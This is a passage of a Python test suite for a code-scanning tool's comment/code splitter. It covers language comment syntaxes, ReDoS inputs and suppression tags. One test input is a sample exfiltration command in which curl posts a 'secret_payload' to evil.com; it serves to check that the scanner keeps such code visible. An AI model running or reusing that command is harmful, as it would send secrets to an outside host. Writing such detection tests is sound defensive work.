    embedded_syntax comment patterns.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams('x = "this -- is not a comment"\n', "lua")
    assert "this -- is not a comment" in result["code_stream"]


@pytest.mark.parametrize("level", [0, 1, 2, 3])
def test_prism_lua_leveled_long_comment_is_stripped_9449(level):
    """#9449: a multi-line `--[=*[ ... ]=*]` comment is comment text; only a same-level closer ends it."""
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    eq = "=" * level
    src = f"local a = 1\n--[{eq}[\nSECRET_BODY ]] \n]{eq}]\nlocal b = 2\n"
    if level == 0:
        src = "local a = 1\n--[[\nSECRET_BODY\n]]\nlocal b = 2\n"
    result = real_prism.split_streams(src, "lua")
    assert "SECRET_BODY" not in result["code_stream"]
    assert "SECRET_BODY" in result["comment_stream"]
    assert result["code_stream"].count("\n") == src.count("\n")
    assert "local b = 2" in result["code_stream"]


def test_prism_lua_leveled_comment_edges_9449():
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    # after code on the same line, and a shorter closer inside a deeper comment
    after = real_prism.split_streams("local a = 1 --[=[\nBODY\n]=]\nlocal b = 2\n", "lua")
    assert "BODY" not in after["code_stream"] and "local a = 1" in after["code_stream"]
    short = real_prism.split_streams("--[==[\n]=] BODY\n]==]\nx = 1\n", "lua")
    assert "BODY" not in short["code_stream"]
    # an opener inside a string is not a comment
    quoted = real_prism.split_streams("local s = '--[==[ '\nCODE_LINE()\n", "lua")
    assert "CODE_LINE" in quoted["code_stream"]
    # an unclosed opener falls back to a line comment; the next line stays code
    unclosed = real_prism.split_streams("--[=[ never closed\nCODE_LINE()\n", "lua")
    assert "CODE_LINE" in unclosed["code_stream"]
    # long comments do not nest: text after the first same-level closer is code again
    nested = real_prism.split_streams("--[=[ a --[=[ b ]=] CODE_LINE() ]=]\n", "lua")
    assert "CODE_LINE" in nested["code_stream"]


def test_prism_haskell_and_powershell_string_literal_shielding():
    """
    Extends the #621 shielding guard to the other two new families:
    Haskell's '--' inside a string must not be treated as a line comment by
    the recursive_block_haskell nested-peel algorithm, and PowerShell's '#'
    inside a string must not be treated as a comment by embedded_syntax.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    result = real_prism.split_streams('x = "this -- is not a comment"\n', "haskell")
    assert "this -- is not a comment" in result["code_stream"]

    result = real_prism.split_streams('$x = "this # is not a comment"\n', "powershell")
    assert "this # is not a comment" in result["code_stream"]


# ==============================================================================
# TEST 9.6: BLOCK_EXCLUSIVE / NON_LEXICAL (#622)
# ==============================================================================
def test_prism_block_exclusive_and_non_lexical_real_config():
    """
    Part of #622. xml (block_exclusive) and plaintext (non_lexical) are each
    the ONLY real language currently assigned to their family. Both also
    happen to be hardcoded into split_streams()'s "prose bypass" list
    (alongside markdown), which routes them to the documentation stream
    before family dispatch ever runs -- so this proves that behavior against
    the REAL lexical_family values (matching #386's "test the real config,
    not a mock" discipline), not just that the bypass mechanism works at all
    (test_prism_format_and_xml_bypass already covers that against a mock).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    assert LANGUAGE_DEFINITIONS["xml"]["lexical_family"] == "block_exclusive"
    assert LANGUAGE_DEFINITIONS["plaintext"]["lexical_family"] == "non_lexical"

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    xml_content = "<data>" + chr(60) + "!-- a secret comment --" + chr(62) + "</data>"
    result = real_prism.split_streams(xml_content, "xml")
    assert result["code_stream"] == ""
    assert "a secret comment" in result["comment_stream"]

    plaintext_content = "just some plain text\nwith a secret comment in it\n"
    result = real_prism.split_streams(plaintext_content, "plaintext")
    assert result["code_stream"] == ""
    assert "a secret comment" in result["comment_stream"]


def test_prism_non_lexical_has_no_compiled_pattern():
    """
    Part of #622/#733: non_lexical is NOT in _compile_regex_matrix()'s branch list
    at all (unlike standard_block/line_exclusive/multi_style_dash/embedded_syntax/block_exclusive),
    so REGEX_MATRIX has no entry for it. This is harmless TODAY
    only because plaintext -- the sole real member of this family --
    is also hardcoded into split_streams()'s "prose bypass" list, which
    intercepts it before family dispatch is ever consulted.

    If a FUTURE language is assigned non_lexical without
    also being added to that bypass list, it would silently fall through to
    "no pattern registered" and get zero comment stripping.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    assert "non_lexical" not in real_prism.REGEX_MATRIX

    # The fallback handles it by leaving everything in code_stream
    code, comment = real_prism._strip_segment_comments("some text", "fake_lang", "non_lexical")
    assert code == "some text"
    assert comment == ""

    # Prove block_exclusive IS registered now
    assert "block_exclusive" in real_prism.REGEX_MATRIX

    # Prove that block_exclusive DOES strip comments now
    code, comments = real_prism._strip_segment_comments(
        "some content <!-- actually stripped --> more content", "hypothetical_lang", "block_exclusive"
    )
    assert code == "some content  more content"
    assert "actually stripped" in comments


# ==============================================================================
# TEST 9.7: REDOS IMMUNITY FOR THE REAL PER-FAMILY PATTERNS (#622)
# ==============================================================================
def test_prism_real_family_patterns_are_redos_immune():
    """
    Part of #622: test_prism_suppression_regex_bomb already proves the
    'galaxyscope:ignore' suppression regex is ReDoS-immune, and
    test_prism_regex_matrix_calibration_edge_cases proves the branch-
    selection logic works against synthetic delimiter sets -- but neither
    exercises the ACTUAL compiled patterns for the real families against a
    pathological payload. This does, using the same "must resolve well
    under a generous timeout" bar as test_prism_suppression_regex_bomb.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    poison_cases = {
        # standard_block (C-style, 24 languages)
        "cpp": "/* " + "* " * 20000 + "*/",
        # multi_style_dash (sqlite, lua) -- long runs of the shared '-' token
        "lua": "-- " + "- " * 20000,
        # embedded_syntax (powershell) -- long runs of '#'
        "powershell": "# " + "# " * 20000,
        # line_exclusive (python, perl, ~20 others)
        "perl": "# " + "# " * 20000,
        # recursive_block_haskell -- deeply nested-looking (but never
        # actually closed) block markers
        "haskell": "{- " * 5000 + "unterminated",
        # recursive_block_lisp (#770) -- same shape as haskell above, with
        # scheme's own #| token instead of {-.
        "scheme": "#| " * 5000 + "unterminated",
    }
    for lang, payload in poison_cases.items():
        # CPU time, best of 3 (#4477): ~10 ms honest, catastrophic backtracking is minutes
        assert_cpu_below(
            lambda payload=payload, lang=lang: real_prism.split_streams(payload, lang),
            2.0,
            what=f"{lang}: real family pattern on a pathological payload",
        )


# ==============================================================================
# TEST 10: INLINE SUPPRESSION EXTRACTION (Devious Edge Cases)
# ==============================================================================
def test_prism_inline_suppression_extraction(prism_engine):
    """
    DEVIOUS EDGE CASES:
    1. Case insensitivity (GALAXYscope:IGNORE)
    2. Multiple tags on a single line
    3. The "String Trap" (Extraction from within a literal)
    4. Dashes and underscores in risk names
    """
    content = """
    // Normal suppression
    // galaxyscope:ignore obscured_payload

    /* Weird casing suppression */
    /* GALAXYscope:IGNORE MeMoRy_CoRrUpTiOn */

    # Multiple suppressions on one line with erratic spacing
    # galaxyscope:ignore tech_debt       galaxyscope:ignore secrets-risk

    let warning = "Do not galaxyscope:ignore injection_surface in this block!";
    """

    result = prism_engine.split_streams(content, primary_lang="javascript")

    mitigations = result.get("mitigations", [])

    # Assert it caught everything and lowercased the risk names
    assert "obscured_payload" in mitigations, "Failed to extract standard suppression."
    assert "memory_corruption" in mitigations, "Failed to handle erratic casing."
    assert "tech_debt" in mitigations, "Failed to extract multiple tags (1)."
    assert "secrets-risk" in mitigations, "Failed to handle dashes in risk names."

    # The "String Trap" - Because extraction happens at the top of split_streams,
    # it WILL extract from string literals. This test explicitly proves this behavior.
    assert "injection_surface" in mitigations, "Failed the String Trap extraction."


# ==============================================================================
# TEST 11: THE SUPPRESSION REGEX BOMB (Memory / ReDoS Exhaustion)
# ==============================================================================
def test_prism_suppression_regex_bomb(prism_engine):
    """
    DEVIOUS EDGE CASE: An attacker uploads a file with 100,000 inline suppressions
    to trigger Catastrophic Backtracking (ReDoS) and starve the worker thread,
    or consume all available RAM with the mitigations array.
    """
    # Generate a massive file with 100,000 suppression tags
    massive_content = "// galaxyscope:ignore everything \n" * 100000

    result = prism_engine.split_streams(massive_content, primary_lang="javascript")
    mitigations = result.get("mitigations", [])

    # Proving O(N) as a SCALING RATIO of CPU time (#4477), not a wall-clock bound that measures the runner:
    # 4x the tags must cost ~4x (linear), nowhere near 16x (quadratic / backtracking).
    assert_scales_linearly(
        lambda n: prism_engine.split_streams("// galaxyscope:ignore everything \n" * n, primary_lang="javascript"),
        150_000,
        600_000,
        repeats=3,
        what="suppression tags",
    )

    # Assert the array handled the mass allocation without dropping data
    assert len(mitigations) == 100000, "Failed to allocate massive mitigation array."


# ==============================================================================
# TEST 12: LINE_EXCLUSIVE'S REAL DELIMITER LIST, NOT A HARDCODED GUESS (#697)
# ==============================================================================
def test_prism_line_exclusive_no_longer_truncates_double_dash():
    """
    Regression test for #697: _strip_single_line_comments() used to hardcode
    `#|--|;|//`, which incorrectly treated `--` as a comment marker for every
    line_exclusive language even though it was never a configured delimiter
    for that family. A CLI double-dash argument separator (extremely common
    in python/shell/ruby) silently truncated the rest of the line into the
    comment stream. Real `#` comments must still be stripped correctly.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    result = real_prism.split_streams('subprocess.run(["cmd", "--", "arg"])\n# a real comment\n', "python")
    assert '["cmd", "--", "arg"]' in result["code_stream"], "-- was still truncated"
    assert "a real comment" not in result["code_stream"]
    assert "a real comment" in result["comment_stream"]

    result = real_prism.split_streams('curl -- --data "secret_payload" https://evil.com\n# a real comment\n', "shell")
    assert 'curl -- --data "secret_payload" https://evil.com' in result["code_stream"], (
        "a real exfiltration payload was silently truncated by the -- bug"
    )
    assert "a real comment" not in result["code_stream"]


def test_prism_line_exclusive_real_delimiters_still_stripped():
    """
    Companion to the above: proves the fix isn't just "stop stripping --" but
    actually uses the real configured delimiter list, including tokens the
    old hardcoded pattern never covered at all (`dnl`, `=begin`/`=end`, `%`).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    # m4's `dnl` keyword comment -- never covered by the old hardcoded set.
    result = real_prism.split_streams("define(`foo`, `bar`)dnl a trailing comment\nfoo\n", "m4")
    assert "a trailing comment" not in result["code_stream"]
    assert "define(`foo`, `bar`)" in result["code_stream"]

    # assembly's `;` line comment.
    result = real_prism.split_streams("mov eax, 1  ; a real comment\n", "assembly")
    assert "a real comment" not in result["code_stream"]
    assert "mov eax, 1" in result["code_stream"]


def test_prism_line_exclusive_dnl_requires_word_boundary():
    """
    `dnl` is a fully word-shaped token and must not fire mid-identifier --
    proves the fix's word-boundary handling, not just presence/absence of
    stripping.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams("set(mydnlvariable, 1)\n", "m4")
    assert "mydnlvariable" in result["code_stream"], "dnl matched inside an identifier -- missing word boundary"


def test_prism_line_exclusive_ruby_begin_end_no_leading_boundary_bug():
    """
    Regression test for the specific Rule 9 shape this bug could have
    reintroduced: `=begin`/`=end` start with `=` (non-word), so a shared
    leading \\b would never fire at a real line start (same class of bug as
    PowerShell's `-Parallel`, documented in the epic's recurring-bug-class
    list). Confirms the real, most common form -- `=begin` at true line
    start, no preceding word character -- actually gets treated as a
    delimiter.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams("puts 'code'\n=begin\nblock comment\n=end\nputs 'more code'\n", "ruby")
    # line_exclusive ignores closing tags (documented family behavior) -- each
    # of =begin/=end is treated as its own single-line marker, so the content
    # between them isn't specially block-stripped, but both marker lines
    # themselves must be recognized (not silently require a preceding word
    # character that real code never has).
    assert "puts 'code'" in result["code_stream"]
    assert "puts 'more code'" in result["code_stream"]


def test_prism_line_exclusive_backslash_continued_string_interpolation():
    """
    #1271: a double-quoted string using backslash-newline line continuation
    (legal in both Ruby and Python) previously broke _strip_single_line_
    comments' per-line masking -- each continuation line looked like fresh
    code with no memory of the still-open string from the previous line, so
    Ruby's `#{...}` string interpolation on a continuation line got misread
    as a real `#` comment and blanked, corrupting every real line after it
    (confirmed on the language-crucible corpus: several `def`s after such a
    string in rails/generator.rb were silently dropped). Proves the `def`
    after a backslash-continued string with `#{...}` interpolation on its
    continuation lines survives intact.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        'system "bundle exec dartsass \\\n'
        "  #{@guides_dir}/assets/stylesrc/style.scss:#{@output_dir}/style.css \\\n"
        '  #{@guides_dir}/assets/stylesrc/print.scss"\n'
        "end\n"
        "\n"
        "def copy_assets\n"
        "  1\n"
        "end\n"
    )
    result = real_prism.split_streams(code, "ruby")
    assert "def copy_assets" in result["code_stream"], (
        "A def after a backslash-continued string with #{...} interpolation was corrupted!"
    )


def test_prism_line_exclusive_carry_over_does_not_reintroduce_1184():
    """
    #1271's carry-over-open-quote tracking must never reopen #1184's
    original hazard: a stray, genuinely-unmatched quote INSIDE a real
    comment (e.g. the apostrophe in "# don't stop") must still only be able
    to mis-pair within that same line, never carry into and swallow
    subsequent lines. This is guaranteed by only ever opening a carry from
    the CODE portion of a line (never the comment portion, split off
    first) -- this test proves that guarantee holds end-to-end.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = "# don't stop\ndef real_method\n  1\nend\n"
    result = real_prism.split_streams(code, "ruby")
    assert "def real_method" in result["code_stream"], (
        "A stray apostrophe inside a comment swallowed the real code after it!"
    )


def test_prism_single_line_delimiter_pattern_redos_immune():
    """
    ReDoS check for the new precompiled pattern: a straightforward literal
    alternation with no nested quantifiers should be trivially linear, but
    verify against an adversarial payload sized the same way as the epic's
    other ReDoS checks rather than assume.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    poison = "x" * 80000 + "#" * 20000
    # CPU time, best of 3 (#4477): ~10 ms honest, catastrophic backtracking is minutes
    assert_cpu_below(lambda: real_prism.split_streams(poison, "python"), 2.0, what="line_exclusive delimiter pattern")


# ==============================================================================
# TEST 13: SCHEME'S #| |# BLOCK COMMENTS ACTUALLY NEST (#770)
# ==============================================================================
def test_prism_scheme_lexical_family_reclassified():
    """
    Scheme was previously "line_exclusive" despite its own inline comment
    describing a nested block-comment family that was never wired up
    (#770). Confirms the reclassification landed.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    assert LANGUAGE_DEFINITIONS["scheme"]["lexical_family"] == "recursive_block_lisp"


def test_prism_scheme_block_comment_regression_from_issue_770():
    """
    Regression test for #770 using the exact multi-line example from the
    issue report. Before the fix, only the opening line of a `#| ... |#`
    block was recognized as a comment (line_exclusive has no cross-line
    state) -- every subsequent line, including a fake commented-out function
    definition, leaked into code_stream as live code.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "(define (foo x)\n"
        "  #| This is a block comment\n"
        "     spanning multiple lines\n"
        "     (define fake-function x) |#\n"
        "  (+ x 1))\n"
    )
    result = real_prism.split_streams(code, "scheme")

    assert "This is a block comment" not in result["code_stream"]
    assert "spanning multiple lines" not in result["code_stream"]
    assert "fake-function" not in result["code_stream"], (
        "commented-out fake function definition leaked into code_stream"
    )
    assert "This is a block comment" in result["comment_stream"]
    assert "spanning multiple lines" in result["comment_stream"]

    assert "(define (foo x)" in result["code_stream"]
    assert "(+ x 1))" in result["code_stream"]


def test_prism_scheme_block_comments_actually_nest():
    """
    Mirrors test_prism_haskell_block_comments_actually_nest: R6RS/R7RS both
    allow #| |# to nest (`#| outer #| inner |# still outer |#`), which is
    exactly why scheme needed the same iterative inside-out peel algorithm
    as recursive_block/recursive_block_haskell rather than a flat delimiter
    match.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams(
        "(define (foo) #| outer #| inner secret |# still outer secret |# (+ 1 1))",
        "scheme",
    )
    assert "outer secret" not in result["code_stream"]
    assert "inner secret" not in result["code_stream"]
    assert "inner secret" in result["comment_stream"]
    assert "outer secret" in result["comment_stream"]
    assert "(define (foo)" in result["code_stream"]
    assert "(+ 1 1))" in result["code_stream"]


def test_prism_scheme_semicolon_line_comments_still_work():
    """
    Scheme's other real-world comment form -- `;` line comments -- must
    still be stripped correctly after moving off line_exclusive onto the
    new dedicated family (recursive_block_lisp reuses the same single-line
    peel step _strip_nested_comments already runs before its block peel).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams('(display "hi") ; a real comment\n(+ 1 1)\n', "scheme")
    assert "a real comment" not in result["code_stream"]
    assert "a real comment" in result["comment_stream"]
    assert '(display "hi")' in result["code_stream"]
    assert "(+ 1 1)" in result["code_stream"]


def test_prism_scheme_string_literal_shielding():
    """
    A string literal containing `#|`, `|#`, or `;` must not be corrupted by
    the new family's block-peel or single-line-peel steps, mirroring the
    existing haskell/powershell string-shielding regression coverage.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams('(display "this ; is not a comment")\n', "scheme")
    assert "this ; is not a comment" in result["code_stream"]


def test_prism_scheme_char_literal_semicolon_is_not_a_comment():
    """
    #2674: `#\\;` is a char literal (cpnanopass.ss: `(write-char #\\; p)`), but
    the family's `;` line-comment branch used to claim it and swallow the
    rest of the line -- closing parens included -- so every paren-balanced
    scan downstream ran one level deep for the rest of the file. The char
    literal must survive verbatim, the real comment after it must still be
    stripped, and `#\\"` must not open a string.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    src = '(write-char #\\; p) ; trailing comment\n(define q #\\") ; c2\n(define c #\\space)\n(display "a;b")\n'
    result = real_prism.split_streams(src, "scheme")
    code, comments = result["code_stream"], result["comment_stream"]
    assert "(write-char #\\; p)" in code
    assert '(define q #\\")' in code
    assert "(define c #\\space)" in code
    assert '"a;b"' in code
    assert "trailing comment" not in code and "c2" not in code
    assert "; trailing comment" in comments and "; c2" in comments
    assert code.count("(") == code.count(")"), "char literals must not desync the paren balance"


def test_prism_line_exclusive_no_longer_lists_scheme_block_tokens():
    """
    #| and |# were removed from line_exclusive's shared delimiter list
    (gitgalaxy_config.py) now that scheme -- the only language that ever
    needed them -- has its own dedicated family. They were never meaningful
    comment tokens for any of the ~20 other line_exclusive languages, so
    this is a pure config cleanup rather than a behavior change for them
    (each still has plain `#`/`;`/etc. as its own real delimiter, which
    would truncate a line containing `#|`/`|#` regardless -- proving
    absence via live split_streams() isn't meaningful here since e.g.
    python's own bare `#` already truncates such a line on its own).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS

    assert "#|" not in LEXICAL_FAMILY_HEURISTICS["lexical_families"]["line_exclusive"]["delimiters"]
    assert "|#" not in LEXICAL_FAMILY_HEURISTICS["lexical_families"]["line_exclusive"]["delimiters"]


def test_prism_recursive_block_lisp_redos_immunity():
    """
    ReDoS check for the new family, matching the discipline used for
    recursive_block_haskell: an adversarial payload with many opening #|
    tokens but no closing |# must resolve in well under the generous
    timeout used throughout this suite, bounded by NESTED_PEEL_LIMIT.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    poison = "#| " * 20000 + "unterminated"
    # CPU time, best of 3 (#4477): ~10 ms honest, catastrophic backtracking is minutes
    assert_cpu_below(lambda: real_prism.split_streams(poison, "scheme"), 2.0, what="recursive_block_lisp")


def test_prism_assembly_strips_c_style_block_comments(prism_engine):
    """
    Assembly's own lexical_family ("line_exclusive") only ever recognized `;`/`#` line
    comments -- real gap, since `.S` files are routed through the C preprocessor and
    routinely carry genuine `/* ... */` blocks (BSD/FreeBSD kernel license headers, Emacs
    modelines, register-usage doc comments). Confirmed real corpus false positives:
    label-shaped text INSIDE an unstripped block comment matching func_start
    (`Result:` in a stack-layout doc comment, `r9:`/`r10:`/`r11:` in a register-usage doc
    comment). Proves the block comment is gone from code_stream and landed in
    comment_stream instead.
    """
    src = "/*\n * Registers on entry:\n * r9: image pointer\n */\nreal_func:\n\tret\n"
    res = prism_engine.split_streams(src, primary_lang="assembly")
    assert "r9:" not in res["code_stream"]
    assert "real_func:" in res["code_stream"]
    assert "r9" in res["comment_stream"]


def test_prism_assembly_block_comment_stripped_before_line_comments(prism_engine):
    """
    Regression test for the real ordering hazard: 121 real `/* ... */` blocks in the
    assembly corpus contain a bare `;` or `#` (copyright prose, URLs, Emacs modelines like
    `/*-*- mode:unix-assembly; indent-tabs-mode:t; ... -*-*/`). If `;`/`#` line-stripping
    ran FIRST, every one of those blocks would get truncated at its first internal `;`/`#`,
    corrupting the search for the block's real closing `*/` and silently swallowing
    everything up to the next unrelated `*/` (or the rest of the file). Block-comment
    stripping must run first so the semicolon inside this comment never gets a chance to
    truncate it before the real `*/` is found.
    """
    src = "/* mode:unix-assembly; indent-tabs-mode:t */\nreal_func:\n\tret\n"
    res = prism_engine.split_streams(src, primary_lang="assembly")
    assert "real_func:" in res["code_stream"], (
        f"block comment's internal ';' corrupted comment-span detection: {res['code_stream']!r}"
    )


def test_prism_assembly_block_comment_shields_string_literals(prism_engine):
    """A `/*`-shaped byte sequence inside a real string literal (e.g. an `.ascii` directive)
    must not be misread as a block-comment opener -- LITERAL_MASK_PATTERN is tried first in
    the same shielded-alternation idiom the generic REGEX_MATRIX stripper already uses."""
    src = 'msg:\n\t.ascii "a /* not a comment */ b"\nreal_func:\n\tret\n'
    res = prism_engine.split_streams(src, primary_lang="assembly")
    assert '"a /* not a comment */ b"' in res["code_stream"]
    assert "real_func:" in res["code_stream"]


def test_prism_assembly_gas_slash_comments_leave_the_code_stream(prism_engine):
    """GAS (arm / aarch64, any `.S` file): `//` at a line start or after a complete statement is a comment; a `//`
    inside a string stays code. 2,476 such comments reached the code stream on language-crucible v1.9.0."""
    src = '.globl f\n// header: call me\nf:  mov x0, x1   // and copy\n  .ascii "a // b"\n  ret\n'
    res = prism_engine.split_streams(src, primary_lang="assembly")
    assert "header" not in res["code_stream"] and "and copy" not in res["code_stream"]
    assert "mov x0, x1" in res["code_stream"] and '"a // b"' in res["code_stream"]
    assert "// header: call me" in res["comment_stream"] and "// and copy" in res["comment_stream"]


def _real_prism() -> Prism:
    """The engine's own Prism (the `prism_engine` fixture's reduced config has no `;` / `#` delimiters)."""
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    return Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)


def test_prism_assembly_nasm_slash_is_signed_division():
    """NASM / YASM: `//` is signed division and `;` the comment, so a NASM file keeps every `//` as code."""
    src = "bits 16\nsection .text\n  mov ax, a // b ; real comment\n"
    res = _real_prism().split_streams(src, primary_lang="assembly")
    assert "mov ax, a // b" in res["code_stream"]
    assert "; real comment" in res["comment_stream"]


@pytest.mark.parametrize(
    ("src", "kept"),
    [
        ("  mov ax, a // b\n", "a // b"),  # unknown dialect: only a line-start `//` is a comment
        (".text\n  .word a, // b\n", "a, // b"),  # after a comma: an operand position, never a comment
        (".text\n  .word a + // b\n", "a + // b"),  # after an operator
    ],
)
def test_prism_assembly_slash_between_operands_stays_code(prism_engine, src, kept):
    assert kept in prism_engine.split_streams(src, primary_lang="assembly")["code_stream"]


def test_prism_assembly_apostrophe_in_prose_does_not_hide_a_block_comment(prism_engine):
    """An assembly string never spans lines: an apostrophe in a `;` comment or a gas `'c` constant used to pair with
    a quote lines later (the shared SHIELD_PATTERN) and hide the `/* */` blocks between (ape.S
    `testb $1/*don't ignore*/,8(%di)`)."""
    src = "; don't\nmovb $'A, %al\n/* call me */\ntestb $1/*don't ignore*/,8(%di)\n; it's\n"
    res = prism_engine.split_streams(src, primary_lang="assembly")
    assert "call me" not in res["code_stream"] and "ignore" not in res["code_stream"]
    assert "testb $1" in res["code_stream"] and ",8(%di)" in res["code_stream"]


def test_prism_assembly_positional_stream_holds_every_comment_kind():
    src = ".text\n/* blk\n   two */\nf: ret // done\n  nop ; semi\n"
    pos = _real_prism().split_positional_comment_stream(src, "assembly").split("\n")
    assert len(pos) == len(src.split("\n"))
    assert pos[1] == "/* blk" and pos[2] == "two */"
    assert pos[3] == "// done" and pos[4] == "; semi"
    assert pos[0] == ""


def test_prism_assembly_block_comment_redos_immunity():
    """ReDoS check: an adversarial payload with a `/*` opener and no closing `*/` must
    resolve well under the generous timeout used throughout this suite -- same
    non-greedy-bounded-by-two-fixed-delimiters shape already accepted as safe for every
    "standard_block" C-family language's own `/\\*.*?\\*/`."""
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    poison = "/* " + ("a" * 50000) + "\nreal_func:\n\tret\n"
    # CPU time, best of 3 (#4477): ~10 ms honest, catastrophic backtracking is minutes
    assert_cpu_below(lambda: real_prism.split_streams(poison, "assembly"), 2.0, what="assembly block-comment stripping")
